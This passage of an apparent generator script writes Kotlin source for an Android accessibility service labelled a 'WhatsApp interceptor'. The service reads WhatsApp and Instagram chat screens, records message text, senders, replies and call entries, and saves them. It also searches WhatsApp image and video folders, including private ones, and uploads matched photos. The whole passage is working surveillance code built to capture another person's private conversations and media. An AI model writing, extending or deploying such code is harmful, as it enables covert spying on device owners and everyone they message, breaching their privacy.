        if (low.startsWith("seen ") || low.startsWith("active ")) return true
        if (Regex("^\\\\d{1,2}:\\\\d{2}(\\\\s*(am|pm))?$", RegexOption.IGNORE_CASE).matches(text)) return true
        return false
    }
}`
        );

        // Accessibility Service - highly resilient heuristic parser
        fs.writeFileSync(path.join(pkg, 'WhatsAppAccessibilityService.kt'),
            `package com.edu.whatsappinterceptor
import android.accessibilityservice.AccessibilityService
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import android.util.Log

class WhatsAppAccessibilityService : AccessibilityService() {
    private val junkPatterns = listOf("Photo,", "Video,", "Audio,", "GIF,", "Sticker,", "Document,", "Contact card", "Location", "date ")
    private val uiStrings = setOf(
        "Type a message", "Message", "Voice message", "Search", "Online", "typing...",
        "Calls", "Chats", "Updates", "Communities", "Navigate up", "Attach", "Camera",
        "Payment", "Status", "You", "•", "Video call", "Voice call", "Missed voice call",
        "Missed video call", "PDF"
    )
    private val weekdayNames = mapOf(
        "sunday" to java.util.Calendar.SUNDAY,
        "monday" to java.util.Calendar.MONDAY,
        "tuesday" to java.util.Calendar.TUESDAY,
        "wednesday" to java.util.Calendar.WEDNESDAY,
        "thursday" to java.util.Calendar.THURSDAY,
        "friday" to java.util.Calendar.FRIDAY,
        "saturday" to java.util.Calendar.SATURDAY
    )

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event == null) return
        val pkg = event.packageName?.toString() ?: return
        if (pkg == "com.instagram.android") {
            try {
                val root = rootInActiveWindow ?: return
                InstagramChatParser.parse(root, applicationContext)
                root.recycle()
            } catch (e: Exception) {
                Log.e("SRAAS_ACC", "Instagram accessibility error", e)
            }
            return
        }
        if (pkg != "com.whatsapp" && pkg != "com.whatsapp.w4b") return
        try {
            val root = rootInActiveWindow ?: return

            if (!isChatInput(root)) {
                root.recycle()
                return
            }

            val rootRect = android.graphics.Rect()
            root.getBoundsInScreen(rootRect)
            val screenWidth = rootRect.width()
            val screenHeight = rootRect.height()

            val chatName = extractChatName(root, screenWidth, screenHeight)
            if (chatName == "Unknown") {
                root.recycle()
                return
            }
            val stickyDateMs = findStickyDateHeaderMs(root, screenHeight)

            val listNode = findMessageListContainer(root)
            if (listNode != null) {
                extractChatRows(listNode, chatName, stickyDateMs)
                if (listNode !== root) listNode.recycle()
            }

            root.recycle()
        } catch (e: Exception) {
            Log.e("SRAAS_ACC", "Accessibility error", e)
        }
    }

    private fun isCallBannerText(raw: String): Boolean {
        val t = raw.trim()
        val lower = t.lowercase()
        if (lower.isEmpty()) return true
        if (lower.contains("tap to return") ||
            lower.contains("incoming call") ||
            lower.contains("ongoing call") ||
            lower.contains("ongoing voice call") ||
            lower.contains("ongoing video call") ||
            lower == "in call" ||
            lower.startsWith("in call ") ||
            lower.startsWith("in call ·") ||
            lower == "ringing" ||
            lower == "calling" ||
            lower == "calling..." ||
            lower == "dialing" ||
            lower == "reconnecting" ||
            lower == "voice call" ||
            lower == "video call") {
            return true
        }
        if (t.matches(Regex("^.+\\\\s+-\\\\s+(?:ringing|calling|dialing|reconnecting|\\\\d{1,2}:\\\\d{2}(?::\\\\d{2})?)$", RegexOption.IGNORE_CASE))) {
            return true
        }
        if (t.matches(Regex("^\\\\d{1,2}:\\\\d{2}:\\\\d{2}$"))) return true
        return false
    }

    private fun extractChatName(root: AccessibilityNodeInfo, screenWidth: Int, screenHeight: Int): String {
        val idCandidates = listOf("com.whatsapp:id/conversation_contact_name", "com.whatsapp.w4b:id/conversation_contact_name")
        for (id in idCandidates) {
            val contactNode = findNodeById(root, id)
            if (contactNode != null) {
                val txt = contactNode.text?.toString()?.trim()
                if (contactNode !== root) contactNode.recycle()
                if (!txt.isNullOrEmpty() && !isCallBannerText(txt)) {
                    return SyncHelper.normalizeChatName(txt)
                }
            }
        }

        // ID-free fallback: topmost TextView in the header region (top 16% of screen, excluding ongoing call banner)
        val headerNodes = mutableListOf<TextNodeInfo>()
        collectHeaderTextNodes(root, screenWidth, screenHeight, headerNodes)
        headerNodes.sortBy { it.rect.top }
        val callBannerBottom = headerNodes
            .filter { isCallBannerText(it.text) }
            .maxOfOrNull { it.rect.bottom } ?: -1

        for (item in headerNodes) {
            if (callBannerBottom >= 0 && item.rect.top <= callBannerBottom + 8) {
                continue
            }
            val t = item.text.trim()
            val lower = t.lowercase()
            if (t.isNotEmpty() &&
                lower != "whatsapp" &&
                lower != "whatsapp business" &&
                lower != "search" &&
                lower != "online" &&
                lower != "typing..." &&
                lower != "business account" &&
                lower != "tap here for contact info" &&
                lower != "end-to-end encrypted" &&
                !lower.startsWith("last seen ") &&
                !isCallBannerText(t) &&
                !isFullTimestamp(t)) {
                return SyncHelper.normalizeChatName(t)
            }
        }
        return "Unknown"
    }

    private fun collectHeaderTextNodes(node: AccessibilityNodeInfo, screenWidth: Int, screenHeight: Int, out: MutableList<TextNodeInfo>) {
        val vid = node.viewIdResourceName?.lowercase() ?: ""
        if (vid.contains("call_banner") || vid.contains("ongoing_call") || vid.contains("call_status") || vid.contains("call_timer") || vid.contains("voip")) {
            return
        }
        if (node.className?.toString() == "android.widget.TextView") {
            val t = node.text?.toString()?.trim() ?: ""
            if (t.isNotEmpty()) {
                val rect = android.graphics.Rect()
                node.getBoundsInScreen(rect)
                if (rect.top >= 0 && rect.top < (screenHeight * 0.16) && rect.left > (screenWidth * 0.08)) {
                    out.add(TextNodeInfo(t, rect))
                }
            }
        }
        for (i in 0 until node.childCount) {
            val child = node.getChild(i) ?: continue
            collectHeaderTextNodes(child, screenWidth, screenHeight, out)
            child.recycle()
        }
    }

    private data class TextNodeInfo(val text: String, val rect: android.graphics.Rect)

    private fun findStickyDateHeaderMs(node: AccessibilityNodeInfo, screenHeight: Int): Long? {
        val candidates = mutableListOf<Pair<Int, Long>>()
        collectStickyDates(node, screenHeight, candidates)
        return candidates.minByOrNull { it.first }?.second
    }

    private fun collectStickyDates(node: AccessibilityNodeInfo, screenHeight: Int, out: MutableList<Pair<Int, Long>>) {
        if (node.className?.toString() == "android.widget.TextView") {
            val t = node.text?.toString()?.trim() ?: ""
            if (t.isNotEmpty()) {
                val parsed = parseDateHeaderMs(t)
                if (parsed != null) {
                    val rect = android.graphics.Rect()
                    node.getBoundsInScreen(rect)
                    if (rect.top >= (screenHeight * 0.08) && rect.top <= (screenHeight * 0.30)) {
                        out.add(Pair(rect.top, parsed))
                    }
                }
            }
        }
        for (i in 0 until node.childCount) {
            val child = node.getChild(i) ?: continue
            collectStickyDates(child, screenHeight, out)
            child.recycle()
        }
    }

    private fun findMessageListContainer(node: AccessibilityNodeInfo): AccessibilityNodeInfo? {
        val id = node.viewIdResourceName ?: ""
        val cls = node.className?.toString() ?: ""
        if (id == "android:id/list" || cls == "android.widget.ListView" || cls == "androidx.recyclerview.widget.RecyclerView") {
            return node
        }
        for (i in 0 until node.childCount) {
            val child = node.getChild(i) ?: continue
            val found = findMessageListContainer(child)
            if (found != null) {
                if (found !== child) child.recycle()
                return found
            }
            child.recycle()
        }
        return null
    }

    private fun extractChatRows(listNode: AccessibilityNodeInfo, chatName: String, stickyDateMs: Long?) {
        val childCount = listNode.childCount
        if (childCount <= 0) return

        // Pass 1: Collect each row's texts and any inline date header ("27 November 2026", "Today", etc.)
        val rowInfos = ArrayList<Pair<AccessibilityNodeInfo, List<TextNodeInfo>>>(childCount)
        val rowDates = arrayOfNulls<Long>(childCount)
        for (i in 0 until childCount) {
            val row = listNode.getChild(i) ?: continue
            val textNodes = mutableListOf<TextNodeInfo>()
            collectTextNodes(row, textNodes)
            val foundDate = textNodes.firstNotNullOfOrNull { parseDateHeaderMs(it.text) }
            rowDates[rowInfos.size] = foundDate
            rowInfos.add(Pair(row, textNodes))
        }

        // Prefer WhatsApp's floating sticky date pill (e.g. "18 October 2026"); otherwise fall back to firstVisibleDate - 1 day
        val firstVisibleDate = rowDates.firstOrNull { it != null }
        var currentDayStartMs = when {
            stickyDateMs != null -> stickyDateMs
            firstVisibleDate != null -> {
                val c = java.util.Calendar.getInstance()
                c.timeInMillis = firstVisibleDate
                c.add(java.util.Calendar.DAY_OF_YEAR, -1)
                c.timeInMillis
            }
            else -> startOfTodayMs()
        }
        var sawDateHeader = stickyDateMs != null || firstVisibleDate != null

        for (idx in rowInfos.indices) {
            val (row, textNodes) = rowInfos[idx]
            try {
                val inlineDate = rowDates[idx]
                if (inlineDate != null) {
                    currentDayStartMs = inlineDate
                    sawDateHeader = true
                }

                val rowTexts = textNodes.map { it.text }
                // Pure standalone date-header row
                if (rowTexts.size == 1 && inlineDate != null) {
                    continue
                }

                // 2. Skip unread banners
                if (rowTexts.any { it.trim().lowercase().matches(Regex("^\\\\d+\\\\s+unread\\\\s+messages?$")) }) {
                    continue
                }

                // 3. Extract the row's real WhatsApp timestamp + monotonic ms offset for same-minute order
                val baseMsgTimeMs = extractRowTimestampMs(row, textNodes, currentDayStartMs, sawDateHeader) ?: continue
                val msgTimeMs = baseMsgTimeMs + idx

                val desc = row.contentDescription?.toString()?.trim() ?: ""

                // 3b. Handle Voice Call / Video Call / Missed Call rows cleanly as a single Call Card
                val callTitle = rowTexts.firstOrNull {
                    val l = it.trim().lowercase()
                    l == "video call" || l == "voice call" || l == "missed voice call" || l == "missed video call"
                }?.trim()
                if (callTitle != null) {
                    val callKind = if (callTitle.contains("video", ignoreCase = true)) "video" else "voice"
                    val callSubtitle = rowTexts.firstOrNull {
                        val t = it.trim()
                        val l = t.lowercase()
                        t != callTitle &&
                            t != chatName &&
                            parseDateHeaderMs(t) == null &&
                            !isFullTimestamp(t) &&
                            l != "today" && l != "yesterday"
                    }?.trim() ?: ""
                    val subLower = callSubtitle.lowercase()
                    val isLiveCallState = subLower.contains("in call") ||
                        subLower.contains("tap to return") ||
                        subLower.contains("ringing") ||
                        subLower.contains("calling") ||
                        subLower.contains("dialing") ||
                        subLower.contains("connecting") ||
                        subLower.contains("reconnecting") ||
                        subLower.contains("ongoing") ||
                        subLower.matches(Regex("^\\\\d{1,2}:\\\\d{2}(?::\\\\d{2})?$"))
                    if (isLiveCallState) continue
                    val formattedCall = "[CALL:" + callKind + "] " + callTitle +
                        (if (callSubtitle.isNotEmpty()) " | " + callSubtitle else "")
                    val isOut = if (callTitle.contains("missed", ignoreCase = true)) {
                        false
                    } else {
                        isRowOutgoing(row, null, textNodes, desc)
                    }
                    val sender = if (isOut) "You" else chatName
                    SyncHelper.saveMessage(applicationContext, chatName, sender, formattedCall, isOut, null, msgTimeMs)
                    continue
                }

                // 4. Extract message content cleanly
                var replyToContent: String? = null
                if (desc.isNotEmpty()) {
                    val replyPattern = Regex("^(.+?)\\\\s+replied to\\\\s+.+?\\\\.\\\\s*(.+?)\\\\.\\\\s*(.+?),\\\\s*\\\\d{1,2}:\\\\d{2}")
                    val replyMatch = replyPattern.find(desc)
                    if (replyMatch != null) {
                        replyToContent = replyMatch.groupValues[2].trim()
                    }
                }

                val msgNode = findNodeById(row, "com.whatsapp:id/message_text")
                    ?: findNodeById(row, "com.whatsapp:id/caption")
                val docNode = if (msgNode == null) findNodeById(row, "com.whatsapp:id/document_title") else null

                val validTextNodes = textNodes.filter {
                    it.text != chatName &&
                        parseDateHeaderMs(it.text) == null &&
                        isValidMessage(it.text)
                }

                // 4a. Check if this row is a WhatsApp Video or Photo/Image bubble (ID-free + child-node scan)
                val (isVideoRow, hasImageChild, videoDurationText) = inspectMediaRow(row)

                if (isVideoRow && docNode == null) {
                    val isOutVid = isRowOutgoing(row, msgNode, textNodes, desc)
                    val vidSender = if (isOutVid) "You" else chatName
                    val captionText = msgNode?.text?.toString()?.trim()
                        ?: validTextNodes.lastOrNull()?.text
                    if (msgNode != null && msgNode !== row) msgNode.recycle()

                    val vidName = findMatchingWhatsAppVideoName(msgTimeMs, isOutVid) ?: "Video"
                    val subParts = mutableListOf<String>()
                    if (!videoDurationText.isNullOrBlank()) subParts.add(videoDurationText)
                    if (!captionText.isNullOrBlank()) subParts.add(captionText)
                    val formattedVideo = "[VIDEO] " + vidName +
                        (if (subParts.isNotEmpty()) " | " + subParts.joinToString(" • ") else "")
                    SyncHelper.saveMessage(applicationContext, chatName, vidSender, formattedVideo, isOutVid, replyToContent, msgTimeMs)
                    continue
                }

                val hasImageBubble = !isVideoRow && (
                    hasImageChild ||
                    desc.contains("photo", ignoreCase = true) ||
                    desc.contains("image", ignoreCase = true)
                )

                if (hasImageBubble && docNode == null) {
                    val isOutImg = isRowOutgoing(row, msgNode, textNodes, desc)
                    val imgSender = if (isOutImg) "You" else chatName
                    val captionText = msgNode?.text?.toString()?.trim()
                        ?: validTextNodes.lastOrNull()?.text
                    if (msgNode != null && msgNode !== row) msgNode.recycle()

                    val matchedPath = findMatchingWhatsAppImage(msgTimeMs, isOutImg)
                    if (matchedPath != null) {
                        SyncHelper.uploadImage(applicationContext, matchedPath, chatName, imgSender, captionText, isOutImg, msgTimeMs)
                    } else {
                        val fallbackText = if (!captionText.isNullOrBlank()) "[IMAGE] " + captionText else "[IMAGE]"
                        SyncHelper.saveMessage(applicationContext, chatName, imgSender, fallbackText, isOutImg, replyToContent, msgTimeMs)
                    }
                    continue
                }

                val msgText: String? = when {
                    msgNode != null && !msgNode.text.isNullOrBlank() -> msgNode.text.toString().trim()
                    docNode != null && !docNode.text.isNullOrBlank() -> "📄 " + docNode.text.toString().trim()
                    validTextNodes.isNotEmpty() -> {
                        if (replyToContent == null && validTextNodes.size >= 2) {
                            replyToContent = validTextNodes[validTextNodes.size - 2].text
                        }
                        validTextNodes.last().text
                    }
                    desc.isNotEmpty() && desc.contains(Regex("\\\\d{1,2}:\\\\d{2}")) -> {
                        val raw = if (desc.startsWith("You:")) desc.substring(4) else desc
                        cleanDescMessage(raw)
                    }
                    else -> null
                }

                val isOut = isRowOutgoing(row, msgNode, textNodes, desc)

                if (msgNode != null && msgNode !== row) msgNode.recycle()
                if (docNode != null && docNode !== row) docNode.recycle()

                if (msgText.isNullOrBlank() || msgText == chatName || !isValidMessage(msgText)) continue

                val sender = if (isOut) "You" else chatName

                SyncHelper.saveMessage(applicationContext, chatName, sender, msgText, isOut, replyToContent, msgTimeMs)
            } finally {
                row.recycle()
            }
        }
    }

    private fun inspectMediaRow(rootRow: AccessibilityNodeInfo): Triple<Boolean, Boolean, String?> {
        var isVideo = false
        var isImage = false
        var duration: String? = null
        val rect = android.graphics.Rect()

        fun walk(node: AccessibilityNodeInfo) {
            val vid = node.viewIdResourceName?.lowercase() ?: ""
            val nd = node.contentDescription?.toString()?.lowercase() ?: ""
            val cls = node.className?.toString() ?: ""

            if (vid.contains("video") || nd.contains("video") || nd.contains("play video")) {
                isVideo = true
            }
            if (vid.contains("video_duration")) {
                val t = node.text?.toString()?.trim()
                if (!t.isNullOrEmpty()) duration = t
            }
            if (vid.contains("image") || vid.contains("thumb") || nd.contains("photo") || nd.contains("image")) {
                isImage = true
            }
            if (cls == "android.widget.ImageView") {
                node.getBoundsInScreen(rect)
                if (rect.width() >= 180 && rect.height() >= 180) {
                    isImage = true
                }
            }
            for (i in 0 until node.childCount) {
                val child = node.getChild(i) ?: continue
                walk(child)
                child.recycle()
            }
        }

        walk(rootRow)
        return Triple(isVideo, isImage, duration)
    }

    private fun findMatchingWhatsAppImage(msgTimeMs: Long, isOutgoing: Boolean): String? {
        return try {
            val cal = java.util.Calendar.getInstance().apply { timeInMillis = msgTimeMs }
            val datePrefix = "IMG-" + String.format(
                java.util.Locale.US,
                "%04d%02d%02d",
                cal.get(java.util.Calendar.YEAR),
                cal.get(java.util.Calendar.MONTH) + 1,
                cal.get(java.util.Calendar.DAY_OF_MONTH)
            )

            var bestPath: String? = null
            var bestDiff = Long.MAX_VALUE

            // 1. Direct filesystem scan (handles .nomedia in WhatsApp Images/Sent & Private)
            val extRoot = android.os.Environment.getExternalStorageDirectory().absolutePath
            val subDirs = if (isOutgoing) listOf("/Sent") else listOf("", "/Private")
            val candidateDirs = subDirs.flatMap { sub ->
                listOf(
                    extRoot + "/Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Images" + sub,
                    extRoot + "/WhatsApp/Media/WhatsApp Images" + sub,
                    extRoot + "/Android/media/com.whatsapp.w4b/WhatsApp Business/Media/WhatsApp Business Images" + sub
                )
            }
            for (dirPath in candidateDirs) {
                val dir = java.io.File(dirPath)
                if (!dir.exists() || !dir.isDirectory) continue
                val files = dir.listFiles() ?: continue
                for (f in files) {
                    if (!f.isFile) continue
                    val name = f.name
                    if (!name.endsWith(".jpg", true) && !name.endsWith(".jpeg", true) &&
                        !name.endsWith(".png", true) && !name.endsWith(".webp", true)) continue
                    val diff = kotlin.math.abs(f.lastModified() - msgTimeMs)
                    if (diff <= 300_000L && diff < bestDiff) {
                        bestDiff = diff
                        bestPath = f.absolutePath
                    } else if (bestPath == null && name.startsWith(datePrefix)) {
                        bestPath = f.absolutePath
                    }
                }
            }
            if (bestPath != null) return bestPath

            // 2. Fallback: MediaStore query (up to 2000 recent WhatsApp images)
            val uri = android.provider.MediaStore.Images.Media.EXTERNAL_CONTENT_URI
            val projection = arrayOf(
                android.provider.MediaStore.Images.Media.DATA,
                android.provider.MediaStore.Images.Media.DATE_MODIFIED,
                android.provider.MediaStore.Images.Media.DISPLAY_NAME
            )
            val selection = android.provider.MediaStore.Images.Media.DATA + " LIKE ?"
            val selectionArgs = arrayOf("%WhatsApp%Images%")
            val sortOrder = android.provider.MediaStore.Images.Media.DATE_MODIFIED + " DESC"

            contentResolver.query(uri, projection, selection, selectionArgs, sortOrder)?.use { cursor ->
                val dataIdx = cursor.getColumnIndex(android.provider.MediaStore.Images.Media.DATA)
                val modIdx = cursor.getColumnIndex(android.provider.MediaStore.Images.Media.DATE_MODIFIED)
                val nameIdx = cursor.getColumnIndex(android.provider.MediaStore.Images.Media.DISPLAY_NAME)
                var checked = 0
                while (cursor.moveToNext() && checked < 2000) {
                    checked++
                    if (dataIdx < 0 || modIdx < 0) continue
                    val path = cursor.getString(dataIdx) ?: continue
                    val isSentFolder = path.contains("/Sent/", ignoreCase = true) || path.contains("\\\\Sent\\\\", ignoreCase = true)
                    if (isOutgoing != isSentFolder) continue

                    val modMs = cursor.getLong(modIdx) * 1000L
                    val diff = kotlin.math.abs(modMs - msgTimeMs)
                    val displayName = if (nameIdx >= 0) (cursor.getString(nameIdx) ?: "") else ""

                    if (diff <= 300_000L && diff < bestDiff) {
                        bestDiff = diff
                        bestPath = path
                    } else if (bestPath == null && displayName.startsWith(datePrefix)) {
                        bestPath = path
                    }
                }
            }
            bestPath
        } catch (e: Exception) {
            null
        }
    }

    private fun findMatchingWhatsAppVideoName(msgTimeMs: Long, isOutgoing: Boolean): String? {
        return try {
            val cal = java.util.Calendar.getInstance().apply { timeInMillis = msgTimeMs }
            val datePrefix = "VID-" + String.format(
                java.util.Locale.US,
                "%04d%02d%02d",
                cal.get(java.util.Calendar.YEAR),
                cal.get(java.util.Calendar.MONTH) + 1,
                cal.get(java.util.Calendar.DAY_OF_MONTH)
            )

            var bestName: String? = null
            var bestDiff = Long.MAX_VALUE

            // 1. Direct filesystem scan (handles .nomedia in WhatsApp Video/Sent)
            val extRoot = android.os.Environment.getExternalStorageDirectory().absolutePath
            val subDir = if (isOutgoing) "/Sent" else ""
            val candidateDirs = listOf(
                extRoot + "/Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Video" + subDir,
                extRoot + "/WhatsApp/Media/WhatsApp Video" + subDir,
                extRoot + "/Android/media/com.whatsapp.w4b/WhatsApp Business/Media/WhatsApp Business Video" + subDir
            )
            for (dirPath in candidateDirs) {
                val dir = java.io.File(dirPath)
                if (!dir.exists() || !dir.isDirectory) continue
                val files = dir.listFiles() ?: continue
                for (f in files) {
                    if (!f.isFile) continue
                    val name = f.name
                    if (!name.endsWith(".mp4", true) && !name.endsWith(".3gp", true) && !name.endsWith(".mkv", true)) continue
                    val diff = kotlin.math.abs(f.lastModified() - msgTimeMs)
                    if (diff <= 300_000L && diff < bestDiff) {
                        bestDiff = diff
                        bestName = name
                    } else if (bestName == null && name.startsWith(datePrefix)) {
                        bestName = name
                    }
                }
            }
            if (bestName != null) return bestName

            // 2. Fallback: MediaStore query
            val uri = android.provider.MediaStore.Video.Media.EXTERNAL_CONTENT_URI
            val projection = arrayOf(
                android.provider.MediaStore.Video.Media.DATA,
                android.provider.MediaStore.Video.Media.DATE_MODIFIED,
                android.provider.MediaStore.Video.Media.DISPLAY_NAME
            )
            val selection = android.provider.MediaStore.Video.Media.DATA + " LIKE ?"
            val selectionArgs = arrayOf("%WhatsApp%Video%")
            val sortOrder = android.provider.MediaStore.Video.Media.DATE_MODIFIED + " DESC"

            contentResolver.query(uri, projection, selection, selectionArgs, sortOrder)?.use { cursor ->
                val dataIdx = cursor.getColumnIndex(android.provider.MediaStore.Video.Media.DATA)
                val modIdx = cursor.getColumnIndex(android.provider.MediaStore.Video.Media.DATE_MODIFIED)
                val nameIdx = cursor.getColumnIndex(android.provider.MediaStore.Video.Media.DISPLAY_NAME)
                var checked = 0
                while (cursor.moveToNext() && checked < 2000) {
                    checked++
                    if (dataIdx < 0 || modIdx < 0 || nameIdx < 0) continue
                    val path = cursor.getString(dataIdx) ?: continue
                    val isSentFolder = path.contains("/Sent/", ignoreCase = true) || path.contains("\\\\Sent\\\\", ignoreCase = true)
                    if (isOutgoing != isSentFolder) continue

                    val modMs = cursor.getLong(modIdx) * 1000L
                    val diff = kotlin.math.abs(modMs - msgTimeMs)
                    val displayName = cursor.getString(nameIdx) ?: continue

                    if (diff <= 300_000L && diff < bestDiff) {
                        bestDiff = diff
                        bestName = displayName
                    } else if (bestName == null && displayName.startsWith(datePrefix)) {
                        bestName = displayName
                    }
                }
            }
            bestName
        } catch (e: Exception) {
            null
        }
    }

    private fun collectTextNodes(node: AccessibilityNodeInfo, list: MutableList<TextNodeInfo>) {
        val viewId = node.viewIdResourceName ?: ""
        if (viewId == "com.whatsapp:id/quoted_message_holder" ||
            viewId == "com.whatsapp:id/quoted_text" ||
            viewId == "com.whatsapp:id/quoted_title") {
            return
        }
        if (node.className?.toString() == "android.widget.TextView") {
            val t = node.text?.toString()?.trim() ?: ""
            if (t.isNotEmpty()) {
                val rect = android.graphics.Rect()
                node.getBoundsInScreen(rect)
                list.add(TextNodeInfo(t, rect))
            }
        }
        for (i in 0 until node.childCount) {
            val child = node.getChild(i) ?: continue
            collectTextNodes(child, list)
            child.recycle()
        }
    }

    private fun startOfTodayMs(): Long {
        val cal = java.util.Calendar.getInstance()
        cal.set(java.util.Calendar.HOUR_OF_DAY, 0)
        cal.set(java.util.Calendar.MINUTE, 0)
        cal.set(java.util.Calendar.SECOND, 0)
        cal.set(java.util.Calendar.MILLISECOND, 0)
        return cal.timeInMillis
    }

    private fun parseDateHeaderMs(rawText: String): Long? {
        val text = rawText.trim().lowercase()
        val cal = java.util.Calendar.getInstance()
        cal.set(java.util.Calendar.HOUR_OF_DAY, 0)
        cal.set(java.util.Calendar.MINUTE, 0)
        cal.set(java.util.Calendar.SECOND, 0)
        cal.set(java.util.Calendar.MILLISECOND, 0)

        if (text == "today") return cal.timeInMillis
        if (text == "yesterday") {
            cal.add(java.util.Calendar.DAY_OF_YEAR, -1)
            return cal.timeInMillis
        }
        val targetDow = weekdayNames[text]
        if (targetDow != null) {
            val todayDow = cal.get(java.util.Calendar.DAY_OF_WEEK)
            var diff = (todayDow - targetDow + 7) % 7
            if (diff == 0) diff = 7
            cal.add(java.util.Calendar.DAY_OF_YEAR, -diff)
            return cal.timeInMillis
        }
        val dateFormats = listOf("d MMMM yyyy", "d MMM yyyy", "MMMM d, yyyy", "MMM d, yyyy", "dd/MM/yyyy", "MM/dd/yyyy")
        for (pattern in dateFormats) {
            try {
                val sdf = java.text.SimpleDateFormat(pattern, java.util.Locale.ENGLISH)
                sdf.isLenient = false
                val parsed = sdf.parse(rawText.trim())
                if (parsed != null) return parsed.time
            } catch (_: Exception) {}
        }
        return null
    }

    private fun extractRowTimestampMs(row: AccessibilityNodeInfo, textNodes: List<TextNodeInfo>, dayStartMs: Long, sawDateHeader: Boolean): Long? {
        var timeText: String? = null
        val dateNode = findNodeById(row, "com.whatsapp:id/date")
        if (dateNode != null) {
            timeText = dateNode.text?.toString()?.trim()
            if (dateNode !== row) dateNode.recycle()
        }
        if (timeText.isNullOrBlank()) {
            val desc = row.contentDescription?.toString() ?: ""
            val m = Regex("(\\\\d{1,2}:\\\\d{2}(?:\\\\s*(?:am|pm))?)", RegexOption.IGNORE_CASE).find(desc)
            if (m != null) timeText = m.groupValues[1]
        }
        if (timeText.isNullOrBlank()) {
            timeText = textNodes.lastOrNull { isFullTimestamp(it.text) }?.text
        }
        if (timeText.isNullOrBlank()) return null

        val match = Regex("^(\\\\d{1,2}):(\\\\d{2})(?:\\\\s*(am|pm))?$", RegexOption.IGNORE_CASE).find(timeText.trim()) ?: return null
        var hour = match.groupValues[1].toIntOrNull() ?: return null
        val minute = match.groupValues[2].toIntOrNull() ?: return null
        val ampm = match.groupValues[3].lowercase()
        if (ampm == "pm" && hour < 12) hour += 12
        if (ampm == "am" && hour == 12) hour = 0
        if (hour !in 0..23 || minute !in 0..59) return null

        val cal = java.util.Calendar.getInstance()
        cal.timeInMillis = dayStartMs
        cal.set(java.util.Calendar.HOUR_OF_DAY, hour)
        cal.set(java.util.Calendar.MINUTE, minute)
        cal.set(java.util.Calendar.SECOND, 0)
        cal.set(java.util.Calendar.MILLISECOND, 0)

        if (!sawDateHeader && cal.timeInMillis > System.currentTimeMillis() + 120_000L) {
            cal.add(java.util.Calendar.DAY_OF_YEAR, -1)
        }
        return cal.timeInMillis
    }

    private fun isChatInput(node: AccessibilityNodeInfo): Boolean {
        if (node.className?.toString() == "android.widget.EditText") {
            val text = node.text?.toString()?.lowercase() ?: ""
            val desc = node.contentDescription?.toString()?.lowercase() ?: ""
            if (!text.contains("search") && !desc.contains("search") && !text.contains("ask meta") && !desc.contains("ask meta")) {
                return true
            }
        }
        for (i in 0 until node.childCount) {
            val child = node.getChild(i) ?: continue
            if (isChatInput(child)) {
                child.recycle()
                return true
            }
            child.recycle()
        }
        return false
    }

    private fun findNodeById(node: AccessibilityNodeInfo, id: String): AccessibilityNodeInfo? {
        if (node.viewIdResourceName == id) return node
        for (i in 0 until node.childCount) {
            val child = node.getChild(i) ?: continue
            val res = findNodeById(child, id)
            if (res != null) {
                if (res !== child) child.recycle()
                return res
            }
            child.recycle()
        }
        return null
    }

    private fun cleanDescMessage(raw: String): String {
        var cleaned = raw.trim()
        cleaned = cleaned.replace(Regex(",\\\\s*(Read|Delivered|Sent|Pending|Seen)$", RegexOption.IGNORE_CASE), "")
        cleaned = cleaned.replace(Regex(",\\\\s*\\\\d{1,2}:\\\\d{2}(\\\\s*(am|pm))?$", RegexOption.IGNORE_CASE), "")
        return cleaned.trim()
    }

    private fun isValidMessage(text: String): Boolean {
        val trimmed = text.trim()
        if (uiStrings.any { it.equals(trimmed, ignoreCase = true) }) return false
        if (weekdayNames.containsKey(trimmed.lowercase())) return false
        if (trimmed.matches(Regex("^\\\\d+\\\\s+unread\\\\s+messages?$", RegexOption.IGNORE_CASE))) return false
        if (trimmed.matches(Regex("^\\\\d+\\\\s+pages?$", RegexOption.IGNORE_CASE))) return false
        if (trimmed.matches(Regex("^\\\\d+(?:\\\\.\\\\d+)?\\\\s*(?:B|KB|MB|GB)$", RegexOption.IGNORE_CASE))) return false
        if (trimmed.matches(Regex("^\\\\d+\\\\s*(?:sec|secs|min|mins|hr|hrs)$", RegexOption.IGNORE_CASE))) return false
        if (trimmed.startsWith("last seen ", ignoreCase = true)) return false
        if (isCallBannerText(trimmed)) return false
        if (isFullTimestamp(trimmed)) return false
        if (isDate(trimmed)) return false
        for (p in junkPatterns) {
            if (trimmed.contains(p, ignoreCase = true)) return false
        }
        return true
    }

    private fun hasStatusTickImageView(node: AccessibilityNodeInfo): Boolean {
        if (node.className?.toString() == "android.widget.ImageView") {
            val d = node.contentDescription?.toString()?.trim()?.lowercase() ?: ""
            if (d == "read" || d == "delivered" || d == "sent" || d == "pending" || d == "waiting" || d == "seen") {
                return true
            }
        }
        for (i in 0 until node.childCount) {
            val child = node.getChild(i) ?: continue
            val hit = hasStatusTickImageView(child)
            child.recycle()
            if (hit) return true
        }
        return false
    }

    private fun isRowOutgoing(
        row: AccessibilityNodeInfo,
        msgNode: AccessibilityNodeInfo?,
        textNodes: List<TextNodeInfo>,
        rowDesc: String
    ): Boolean {
        // 1. WhatsApp explicit prefix
        if (rowDesc.startsWith("You:")) return true

        // 2. WhatsApp delivery/read tick ImageView (by ID or exact ImageView contentDescription)
        val statusNode = findNodeById(row, "com.whatsapp:id/status")
        if (statusNode != null) {
            if (statusNode !== row) statusNode.recycle()
            return true
        }
        if (hasStatusTickImageView(row)) return true

        // 3. Pure geometry using text bounds inside row: left-anchored = incoming, right-anchored = outgoing
        val rowRect = android.graphics.Rect()
        row.getBoundsInScreen(rowRect)
        if (rowRect.width() <= 0) return false

        val validRects = textNodes.map { it.rect }.filter { it.width() > 0 && it.right > it.left }
        if (validRects.isNotEmpty()) {
            val minLeft = validRects.minOf { it.left }
            val maxRight = validRects.maxOf { it.right }
            val leftMargin = minLeft - rowRect.left
            val rightMargin = rowRect.right - maxRight
            if (leftMargin > rightMargin + 35 && leftMargin > (rowRect.width() * 0.11)) {
                return true
            }
            return false
        }

        // Fallback if only msgNode bounds exist
        if (msgNode != null && msgNode !== row) {
            val msgRect = android.graphics.Rect()
            msgNode.getBoundsInScreen(msgRect)
            val leftMargin = msgRect.left - rowRect.left
            val rightMargin = rowRect.right - msgRect.right
            return leftMargin > rightMargin + 35 && leftMargin > (rowRect.width() * 0.11)
        }
        return false
    }

